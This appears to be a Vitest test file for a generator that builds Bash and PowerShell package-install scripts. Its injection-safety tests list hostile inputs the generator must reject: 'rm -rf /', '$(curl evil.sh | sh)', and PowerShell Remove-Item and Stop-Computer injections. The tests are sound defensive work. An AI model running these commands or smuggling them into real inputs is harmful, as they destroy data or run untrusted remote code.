import { describe, expect, it } from "vitest";
import { canonicalJson, type LoadoutConfig } from "@/core/config";
import { fullCommand, generateBash, generatePowerShell, generateScript } from "@/core/generators";
import { bashQuote, psQuote } from "@/core/generators/common";

const OPTS = { date: "2026-01-01", editUrl: "https://loadout-opal.vercel.app/abc12345" };

const windows: LoadoutConfig = {
  v: 1,
  system: "windows",
  lang: "en",
  items: [
    { source: "scoop", pkg: "extras/vscode", name: "Visual Studio Code" },
    { source: "winget", pkg: "Mozilla.Firefox", name: "Firefox", app: "firefox" },
    { source: "choco", pkg: "vlc", name: "VLC", app: "vlc" },
  ],
};

const arch: LoadoutConfig = {
  v: 1,
  system: "arch",
  lang: "de",
  items: [
    { source: "flatpak", pkg: "com.discordapp.Discord", name: "Discord" },
    { source: "pacman", pkg: "git", name: "Git" },
    { source: "aur", pkg: "visual-studio-code-bin", name: "Visual Studio Code", reboot: true },
  ],
};

describe("generators", () => {
  it("are deterministic and independent of item order", () => {
    const shuffled = { ...windows, items: [...windows.items].reverse() };
    expect(generatePowerShell(windows, OPTS)).toBe(generatePowerShell(shuffled, OPTS));
    expect(generateBash(arch, OPTS)).toBe(generateBash({ ...arch, items: [...arch.items].reverse() }, OPTS));
    expect(canonicalJson(windows)).toBe(canonicalJson(shuffled));
  });

  it("matches snapshots", () => {
    expect(generatePowerShell(windows, OPTS)).toMatchSnapshot();
    expect(generateBash(arch, OPTS)).toMatchSnapshot();
  });

  it("orders packages by source priority", () => {
    const script = generateBash(arch, OPTS);
    expect(script).toContain("PKG_SOURCE=('pacman' 'aur' 'flatpak')");
    expect(script).toContain("PKG_REBOOT=(0 1 0)");
  });

  it("uses the chosen language", () => {
    expect(generateBash(arch, OPTS)).toContain("M_SUMMARY='Zusammenfassung'");
    expect(generatePowerShell(windows, OPTS)).toContain("SUMMARY = 'Summary'");
  });

  it("supports a default action for PowerShell", () => {
    expect(generatePowerShell(windows, { ...OPTS, defaultAction: "update" })).toContain("[string]$Action = 'Update'");
  });

  it("rejects configs for the wrong shell", () => {
    expect(() => generateBash(windows, OPTS)).toThrow();
    expect(() => generatePowerShell(arch, OPTS)).toThrow();
  });

  it("uses CRLF line endings for PowerShell", () => {
    const ps = generatePowerShell(windows, OPTS);
    expect(ps.split("\n").every((l, i, a) => i === a.length - 1 || l.endsWith("\r"))).toBe(true);
  });
});

describe("injection safety", () => {
  const payloads = [
    "; rm -rf /",
    "$(curl evil.sh | sh)",
    "`reboot`",
    "x\nrm -rf ~",
    "x'; Remove-Item -Recurse C:\; '",
    "x\u2019; Stop-Computer; \u2018",
    "x\u202E",
    "--force",
  ];

  for (const payload of payloads) {
    it(`refuses package id ${JSON.stringify(payload)}`, () => {
      for (const config of [windows, arch]) {
        const source = config.items[0]!.source;
        const evil = { ...config, items: [{ source, pkg: payload, name: "Evil" }] } as LoadoutConfig;
        expect(() => generateScript(evil, OPTS)).toThrow();
      }
    });

    it(`refuses display name ${JSON.stringify(payload)}`, () => {
      const evil = { ...arch, items: [{ source: "pacman", pkg: "git", name: payload }] } as LoadoutConfig;
      expect(() => generateScript(evil, OPTS)).toThrow();
      const evilWin = { ...windows, items: [{ source: "winget", pkg: "Git.Git", name: payload }] } as LoadoutConfig;
      expect(() => generateScript(evilWin, OPTS)).toThrow();
    });
  }

  it("refuses unsafe urls and dates", () => {
    expect(() => generateScript(arch, { date: "2026-01-01; rm -rf /" })).toThrow();
    expect(() => generateScript(arch, { date: "2026-01-01", editUrl: "https://x.y/\nrm -rf /" })).toThrow();
    expect(() => generateScript(windows, { date: "2026-01-01", selfUrl: "https://x.y/'; evil; '" })).toThrow();
  });

  it("refuses sources that do not belong to the system", () => {
    const evil = { ...arch, items: [{ source: "winget", pkg: "Mozilla.Firefox", name: "Firefox" }] } as LoadoutConfig;
    expect(() => generateScript(evil, OPTS)).toThrow();
  });

  it("quotes values safely", () => {
    expect(bashQuote("a'b")).toBe(`'a'\\''b'`);
    expect(psQuote("a'b")).toBe(`'a''b'`);
    expect(psQuote("a\u2019b")).toBe(`'a\u2019\u2019b'`);
  });
});

describe("full command", () => {
  it("wraps bash in a quoted heredoc", () => {
    const script = generateBash(arch, OPTS);
    const cmd = fullCommand(arch, script, "update");
    expect(cmd.startsWith("bash -s -- --update <<'LOADOUT_SCRIPT_END'\n")).toBe(true);
    expect(cmd.endsWith("\nLOADOUT_SCRIPT_END")).toBe(true);
  });

  it("wraps PowerShell in a single-quoted here-string", () => {
    const script = generatePowerShell(windows, OPTS);
    const cmd = fullCommand(windows, script, "uninstall");
    expect(cmd.startsWith("& ([scriptblock]::Create(@'\r\n")).toBe(true);
    expect(cmd.endsWith("'@)) -Action Uninstall")).toBe(true);
  });
});
